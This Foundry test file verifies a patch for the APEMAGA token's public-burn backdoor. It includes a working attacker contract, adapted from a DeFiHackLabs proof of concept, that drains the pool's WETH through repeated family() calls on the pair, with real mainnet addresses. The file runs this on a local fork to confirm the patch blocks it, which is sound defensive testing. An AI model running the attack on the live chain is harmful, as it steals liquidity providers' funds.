// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the APEMAGA (June 2024) public-burn backdoor.
//
// The fix (patch/fix.diff): family(account) now requires account == _msgSender(), so the
// hidden 99.9% burn in _approve_ can only hit the caller's own balance. The patched
// runtime in patch/runtime/<address>.hex is the patched source (patch/src/Tonken.sol)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-06-APEMAGA_exp --match-path test/APEMAGA_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function totalSupply() external view returns (uint256);
}

interface IAPEMAGA is IERC20Min {
    function family(address account) external;
}

interface IPair {
    function sync() external;
    function getReserves() external view returns (uint112, uint112, uint32);
}

interface IRouter {
    function swapExactETHForTokens(uint256 amountOutMin, address[] calldata path, address to, uint256 deadline)
        external
        payable
        returns (uint256[] memory amounts);
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory amounts);
}

IPair constant PAIR = IPair(0x85705829c2f71EE3c40A7C28f6903e7c797c9433);
IRouter constant ROUTER = IRouter(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);
IAPEMAGA constant APEMAGA = IAPEMAGA(0x56FF4AfD909AA66a1530fe69BF94c74e6D44500C);
IERC20Min constant WETH = IERC20Min(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);

/// The DeFiHackLabs attack from test/APEMAGA_exp.sol (ContractTest.attack), moved into its
/// own contract so it can run against both versions.
contract APEMAGAAttacker {
    receive() external payable {}

    function attack() external {
        address[] memory path = new address[](2);
        path[0] = address(WETH);
        path[1] = address(APEMAGA);
        ROUTER.swapExactETHForTokens{value: 0.1 ether}(0, path, address(this), block.timestamp + 120);

        APEMAGA.family(address(PAIR));
        APEMAGA.family(address(PAIR));
        APEMAGA.family(address(PAIR));

        PAIR.sync();

        path[0] = address(APEMAGA);
        path[1] = address(WETH);
        APEMAGA.approve(address(ROUTER), 99_999_999 ether);
        ROUTER.swapExactTokensForTokens(APEMAGA.balanceOf(address(this)), 0, path, address(this), type(uint256).max);
    }
}

contract APEMAGAPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x56ff4afd909aa66a1530fe69bf94c74e6d44500c.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 20_175_261);
        vm.label(address(APEMAGA), "APEMAGA");
        vm.label(address(PAIR), "Pair");
    }

    function _applyPatch() internal {
        vm.etch(address(APEMAGA), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (APEMAGAAttacker attacker) {
        attacker = new APEMAGAAttacker();
        vm.deal(address(attacker), 0.1 ether);
    }

    /// Control: on the original code the attack drains the pool's WETH.
    function test_vulnerable_exploitDrainsPool() public {
        uint256 pairWethBefore = WETH.balanceOf(address(PAIR));
        APEMAGAAttacker attacker = _newAttacker();
        attacker.attack();
        uint256 profit = WETH.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: pair WETH before", pairWethBefore, 18);
        emit log_named_decimal_uint("vulnerable: attacker WETH after", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair WETH after", WETH.balanceOf(address(PAIR)), 18);
        assertEq(profit, 9_246_306_107_867_500_219, "attacker takes the pool's WETH");
        assertLt(WETH.balanceOf(address(PAIR)), 0.001 ether, "pool WETH drained");
    }

    /// The patched token: family(pair) reverts, the attack rolls back, the pool is intact.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairWethBefore = WETH.balanceOf(address(PAIR));
        uint256 pairApeBefore = APEMAGA.balanceOf(address(PAIR));
        uint256 supplyBefore = APEMAGA.totalSupply();
        APEMAGAAttacker attacker = _newAttacker();

        vm.expectRevert(bytes("ERC20: can only burn your own tokens"));
        attacker.attack();

        emit log_named_decimal_uint("patched: pair APEMAGA", APEMAGA.balanceOf(address(PAIR)), 18);
        emit log_named_decimal_uint("patched: pair WETH", WETH.balanceOf(address(PAIR)), 18);
        assertEq(WETH.balanceOf(address(PAIR)), pairWethBefore, "pool WETH untouched");
        assertEq(APEMAGA.balanceOf(address(PAIR)), pairApeBefore, "pool APEMAGA not burned");
        assertEq(APEMAGA.totalSupply(), supplyBefore, "no supply destroyed");
        assertEq(WETH.balanceOf(address(attacker)), 0, "attacker gets no WETH");
        assertEq(address(attacker).balance, 0.1 ether, "the 0.1 ETH buy was rolled back too");
    }

    /// Honest flow on the patched token: buy, transfer and sell work; family() still burns
    /// the caller's own balance but cannot touch anyone else's.
    function test_patched_tradingWorksAndFamilyOnlyBurnsOwnBalance() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        vm.deal(alice, 1 ether);

        address[] memory path = new address[](2);
        path[0] = address(WETH);
        path[1] = address(APEMAGA);
        vm.prank(alice);
        ROUTER.swapExactETHForTokens{value: 0.1 ether}(0, path, alice, block.timestamp);
        uint256 bought = APEMAGA.balanceOf(alice);
        assertGt(bought, 0, "buy works");

        vm.prank(alice);
        APEMAGA.transfer(bob, bought / 2);
        assertEq(APEMAGA.balanceOf(bob), bought / 2, "transfer works");

        uint256 pairApe = APEMAGA.balanceOf(address(PAIR));
        vm.prank(alice);
        vm.expectRevert(bytes("ERC20: can only burn your own tokens"));
        APEMAGA.family(address(PAIR));
        assertEq(APEMAGA.balanceOf(address(PAIR)), pairApe, "pair balance untouched");

        // bob sells his half back into the pool.
        path[0] = address(APEMAGA);
        path[1] = address(WETH);
        uint256 bobHalf = APEMAGA.balanceOf(bob);
        vm.startPrank(bob);
        APEMAGA.approve(address(ROUTER), bobHalf);
        ROUTER.swapExactTokensForTokens(bobHalf, 0, path, bob, block.timestamp);
        vm.stopPrank();
        emit log_named_decimal_uint("bob sold APEMAGA for WETH", WETH.balanceOf(bob), 18);
        assertGt(WETH.balanceOf(bob), 0.04 ether, "sell works at a fair price");

        // family(self) still runs _approve_ on the caller's own balance.
        uint256 aliceBefore = APEMAGA.balanceOf(alice);
        uint256 supplyBefore = APEMAGA.totalSupply();
        vm.prank(alice);
        APEMAGA.family(alice);
        uint256 burned = aliceBefore - APEMAGA.balanceOf(alice);
        emit log_named_decimal_uint("alice burned (own balance)", burned, 18);
        assertEq(burned, aliceBefore * 999 / 1000, "family(self) burns 99.9% of the caller's own balance");
        assertEq(supplyBefore - APEMAGA.totalSupply(), burned, "supply drops by the same amount");
    }
}
